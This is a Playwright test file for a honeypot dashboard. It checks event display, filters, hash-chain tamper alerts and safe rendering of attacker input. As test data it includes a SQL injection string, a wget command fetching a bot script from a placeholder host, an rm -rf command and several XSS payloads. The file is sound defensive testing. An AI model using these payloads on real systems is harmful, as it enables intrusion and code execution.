"""Dashboard tests in a real browser against the real backend.

Needs the Python `playwright` package and Chrome/Chromium. Set
HONEYGUARD_CHROME to the browser executable if it is not found
automatically. Skipped when either is unavailable."""
import os
import shutil
import sqlite3

import pytest
import requests

from backend.config import Settings
from scripts.backup_db import backup
from tests.conftest import free_port, make_event

sync_api = pytest.importorskip(
    "playwright.sync_api", reason="playwright is not installed")


def find_chrome():
    explicit = os.environ.get("HONEYGUARD_CHROME")
    if explicit:
        return explicit
    for name in ("google-chrome", "chromium", "chromium-browser", "chrome"):
        path = shutil.which(name)
        if path:
            return path
    return None


@pytest.fixture(scope="module")
def browser():
    with sync_api.sync_playwright() as p:
        chrome = find_chrome()
        try:
            if chrome:
                b = p.chromium.launch(executable_path=chrome, args=["--no-sandbox"])
            else:
                b = p.chromium.launch()
        except Exception as exc:                         # noqa: BLE001
            pytest.skip(f"no usable Chrome/Chromium: {exc}")
        yield b
        b.close()


class Site:
    """Lite backend on a fixed port that can be stopped and restarted."""

    def __init__(self, settings):
        self.settings = settings
        self.port = free_port()
        self.base = f"http://127.0.0.1:{self.port}"
        self.server = None
        self.start()

    def start(self):
        import threading
        from backend.lite_server import create_server
        self.server = create_server(self.settings, "127.0.0.1", self.port)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def stop(self):
        if self.server:
            self.server.stop()
            self.server = None

    def post(self, **overrides):
        r = requests.post(self.base + "/attacks", json=make_event(**overrides),
                          timeout=10)
        assert r.status_code == 201, r.text
        return r.json()


@pytest.fixture
def site(tmp_path):
    s = Site(Settings(db_path=str(tmp_path / "ui.db"), checkpoint_every=0))
    yield s
    s.stop()


@pytest.fixture
def page(browser, site):
    context = browser.new_context(viewport={"width": 1320, "height": 900})
    pg = context.new_page()
    pg.problems, pg.requested = [], []
    pg.on("pageerror", lambda e: pg.problems.append(f"pageerror: {e}"))
    pg.on("console", lambda m: m.type == "error" and pg.problems.append(m.text))
    pg.on("request", lambda r: pg.requested.append(r.url))
    pg.on("dialog", lambda d: (pg.problems.append("dialog opened"), d.dismiss()))
    # Fast refresh so tests do not wait 15 s; everything else is the shipped page.
    pg.route("**/js/config.js", lambda route: route.fulfill(
        content_type="application/javascript",
        body="window.HONEYGUARD_CONFIG = {API_BASE: '', REFRESH_MS: 700, "
             "PAGE_SIZE: 25, CHAIN_BLOCKS_SHOWN: 28};"))
    yield pg
    context.close()


def open_dashboard(page, site):
    page.goto(site.base + "/ui/")
    page.wait_for_selector("#seal[data-state]")


def rows(page):
    return page.locator("#events tbody tr")


def wait_until(check, timeout=6.0):
    """Poll from Python: the page's CSP forbids evaluating script strings."""
    import time
    deadline = time.time() + timeout
    while time.time() < deadline:
        if check():
            return
        time.sleep(0.05)
    assert check(), "condition not reached in time"


def wait_rows(page, n):
    wait_until(lambda: rows(page).count() == n)


def wait_text(page, selector, text, exact=True):
    wait_until(lambda: (page.inner_text(selector) == text) if exact
               else (text in page.inner_text(selector)))


def test_empty_database_explains_what_will_appear(page, site):
    open_dashboard(page, site)
    assert page.inner_text("#seal-title") == "Hash chain intact"
    assert "No events recorded yet" in page.inner_text("#events-empty")
    assert page.inner_text("#count") == "0 events"
    assert "no heartbeat received" in page.inner_text("#status")
    assert page.locator("#chain li").count() == 1          # genesis only
    assert page.problems == []


def test_shows_real_stored_events_and_totals(page, site):
    site.post(protocol="HTTP", endpoint="/admin/login", method="POST",
              payload="username=admin&password=x' OR '1'='1")
    site.post(protocol="TELNET", service="telnet", endpoint="telnet/command",
              method="COMMAND", payload="wget http://198.51.100.9/bot.sh",
              source_ip="198.51.100.7")
    site.post(protocol="MQTT", service="mqtt", endpoint="#", method="SUBSCRIBE",
              payload="filters=#", source_ip="192.0.2.80")
    requests.post(site.base + "/nodes/heartbeat", json={
        "node_id": "HONEYGUARD-ESP32-01", "uptime_s": 60, "ip": "192.168.4.20",
        "services": "http,telnet,mqtt"}, timeout=5)
    open_dashboard(page, site)

    assert rows(page).count() == 3
    first = rows(page).nth(0).inner_text()
    assert "MQTT" in first and "mqtt wildcard subscription" in first and "#" in first
    assert "critical 90" in rows(page).nth(1).inner_text()
    assert "sql injection attempt" in rows(page).nth(2).inner_text()
    assert "demo data" not in page.inner_text("#events")

    api = requests.get(site.base + "/dashboard/stats", timeout=5).json()
    totals = page.inner_text("#totals")
    assert f"Events\n{api['total_attacks']}" in totals
    assert f"High or critical\n{api['high_risk_attacks']}" in totals
    assert "3 events sealed in 4 blocks" in page.inner_text("#seal-sub")
    assert page.locator("#chain li").count() == 4
    status = page.inner_text("#status")
    assert "HONEYGUARD-ESP32-01" in status and "online, 192.168.4.20" in status
    assert status.count("listening") == 3
    assert page.inner_text("#by-protocol").split() == ["HTTP", "1", "MQTT", "1", "TELNET", "1"]
    assert page.problems == []


def test_attacker_text_is_shown_as_text_never_run(page, site):
    hostile = '<img src=x onerror="window.__xss=1"><script>window.__xss=2</script>'
    site.post(endpoint="/" + hostile, payload=hostile + '"><svg onload=alert(1)>',
              node_id="NODE-1")
    site.post(protocol="MQTT", service="mqtt", method="PUBLISH",
              endpoint="</td><script>alert(1)</script>", payload="javascript:alert(1)")
    open_dashboard(page, site)
    assert rows(page).count() == 2
    assert "<img src=x onerror=" in rows(page).nth(1).inner_text()   # literal text
    rows(page).nth(1).click()
    page.wait_for_selector("dialog[open]")
    assert hostile in page.inner_text("#detail-fields")
    assert page.evaluate("window.__xss") is None
    assert page.locator("#events img, #events script, #detail img, #detail svg").count() == 0
    assert page.problems == []


def test_filters_search_and_paging(page, site):
    for i in range(30):
        site.post(endpoint=f"/page{i}", source_ip=f"203.0.113.{i + 1}")
    site.post(protocol="TELNET", service="telnet", endpoint="telnet/command",
              method="COMMAND", payload="rm -rf /tmp/x")
    site.post(protocol="MQTT", service="mqtt", endpoint="home/door",
              method="PUBLISH", payload="data=unlock")
    open_dashboard(page, site)

    assert rows(page).count() == 25
    assert page.inner_text("#page") == "1 to 25 of 32"
    assert page.is_disabled("#prev")
    page.click("#next")
    wait_text(page, "#page", "26 to 32 of 32")
    assert rows(page).count() == 7 and page.is_disabled("#next")
    page.click("#prev")
    wait_text(page, "#page", "1 to 25 of 32")

    page.select_option("select[name=protocol]", "TELNET")
    wait_rows(page, 1)
    assert "command injection attempt" in rows(page).nth(0).inner_text()
    assert page.inner_text("#count") == "1 event match"

    page.select_option("select[name=severity]", "low")
    page.wait_for_selector("#events-empty:not([hidden])")
    assert "No events match these filters" in page.inner_text("#events-empty")

    page.click("button[type=reset]")
    wait_rows(page, 25)

    page.select_option("select[name=severity]", "critical")
    wait_rows(page, 1)
    page.click("button[type=reset]")
    wait_rows(page, 25)

    page.fill("input[name=q]", "page17")
    wait_rows(page, 1)
    assert "/page17" in rows(page).nth(0).inner_text()
    page.fill("input[name=q]", "")

    options = page.locator("#type-filter option").all_inner_texts()
    assert options == ["All", "unknown", "command injection attempt"]
    page.select_option("#type-filter", "unknown")
    wait_text(page, "#count", "31 events match")

    page.select_option("#type-filter", "")
    page.select_option("select[name=window]", "3600")
    wait_text(page, "#count", "32 events match")
    assert page.problems == []


def test_event_detail_shows_rules_reasons_and_hashes(page, site):
    event = site.post(endpoint="/admin", payload="q=1 UNION SELECT a FROM b")
    open_dashboard(page, site)
    rows(page).nth(0).focus()
    page.keyboard.press("Enter")                              # keyboard access
    page.wait_for_selector("dialog[open]")
    text = page.inner_text("#detail")
    assert "Event 1: sql injection attempt" in text
    assert "matches the content sealed in block 1" in text
    assert "HG-SQL-001, HG-HTTP-PATH-001" in text
    assert "SQL injection indicator" in text
    assert event["block_hash"] in text and event["event_uid"] in text
    page.click("#detail-close")
    assert page.locator("dialog[open]").count() == 0


def test_new_events_appear_without_reloading(page, site):
    open_dashboard(page, site)
    assert rows(page).count() == 0
    site.post(endpoint="/late")
    wait_rows(page, 1)
    assert "2 blocks" in page.inner_text("#seal-sub")


def test_tampering_is_shown_then_cleared_after_restore(page, site, tmp_path):
    for i in range(5):
        site.post(payload=f"p{i}")
    good_copy = str(tmp_path / "good.db")
    backup(site.settings.db_path, good_copy)
    open_dashboard(page, site)
    assert page.get_attribute("#seal", "data-state") == "sound"
    assert page.is_hidden("#failures")

    conn = sqlite3.connect(site.settings.db_path)
    conn.execute("UPDATE events SET source_ip='10.0.0.1' WHERE id=3")
    conn.commit()
    conn.close()

    page.wait_for_selector("#seal[data-state=breach]", timeout=5000)
    assert page.inner_text("#seal-title") == "Integrity check failed: 1 finding"
    finding = page.locator("#failures tbody tr").nth(0).inner_text().split("\t")
    assert finding[:3] == ["EVENT_CONTENT_MISMATCH", "3", "3"]
    failed = page.locator("#chain li.failed").all_inner_texts()
    assert failed == ["3"]
    rows(page).nth(2).click()                                 # event 3
    page.wait_for_selector("dialog[open]")
    assert "does not match its block" in page.inner_text("#detail-integrity")
    page.click("#detail-close")

    shutil.copyfile(good_copy, site.settings.db_path)         # restore backup
    page.wait_for_selector("#seal[data-state=sound]", timeout=5000)
    assert page.is_hidden("#failures")
    assert page.locator("#chain li.failed").count() == 0


def test_record_checkpoint_button(page, site):
    site.post()
    open_dashboard(page, site)
    assert "No checkpoints recorded yet" in page.inner_text("#seal-sub")
    page.click("#checkpoint")
    wait_text(page, "#seal-sub", "1 checkpoints checked", exact=False)
    assert requests.get(site.base + "/blockchain/checkpoints", timeout=5).json()[0][
        "block_index"] == 1


def test_backend_outage_is_reported_and_recovers(page, site):
    site.post(endpoint="/before")
    open_dashboard(page, site)
    assert page.is_hidden("#banner")

    site.stop()
    page.wait_for_selector("#banner:not([hidden])", timeout=6000)
    assert "Cannot reach the backend" in page.inner_text("#banner")
    assert page.inner_text("#updated") == "Not updating"
    assert rows(page).count() == 1                            # last data kept

    site.start()
    site.post(endpoint="/after")
    page.wait_for_selector("#banner", state="hidden", timeout=6000)
    wait_rows(page, 2)


def test_admin_token_flow(browser, tmp_path):
    site = Site(Settings(db_path=str(tmp_path / "t.db"), checkpoint_every=0,
                         admin_token="lab-admin"))
    try:
        site.post(endpoint="/secret-path")
        context = browser.new_context()
        page = context.new_page()
        page.goto(site.base + "/ui/")
        page.wait_for_selector("#token-form:not([hidden])")
        assert page.is_hidden("#main")
        assert "/secret-path" not in page.content()

        page.fill("#token-input", "wrong")
        page.click("#token-form button")
        page.wait_for_selector("#banner:not([hidden])")
        assert "not accepted" in page.inner_text("#banner")

        page.fill("#token-input", "lab-admin")
        page.click("#token-form button")
        page.wait_for_selector("#events tbody tr")
        assert "/secret-path" in page.inner_text("#events")
        assert page.is_hidden("#token-form") and page.is_hidden("#banner")
        context.close()
    finally:
        site.stop()


def test_page_loads_nothing_from_other_hosts(page, site):
    site.post()
    open_dashboard(page, site)
    assert page.requested and all(u.startswith(site.base) for u in page.requested)
    html = requests.get(site.base + "/ui/", timeout=5).text
    assert "<script>" not in html and "style=" not in html    # CSP-clean
    assert page.problems == []


def test_usable_on_a_phone_width(browser, site):
    for i in range(3):
        site.post(endpoint=f"/m{i}")
    context = browser.new_context(viewport={"width": 390, "height": 800})
    page = context.new_page()
    page.goto(site.base + "/ui/")
    page.wait_for_selector("#events tbody tr")
    overflow = page.evaluate(
        "document.documentElement.scrollWidth - document.documentElement.clientWidth")
    assert overflow <= 1, f"page scrolls sideways by {overflow}px"
    context.close()
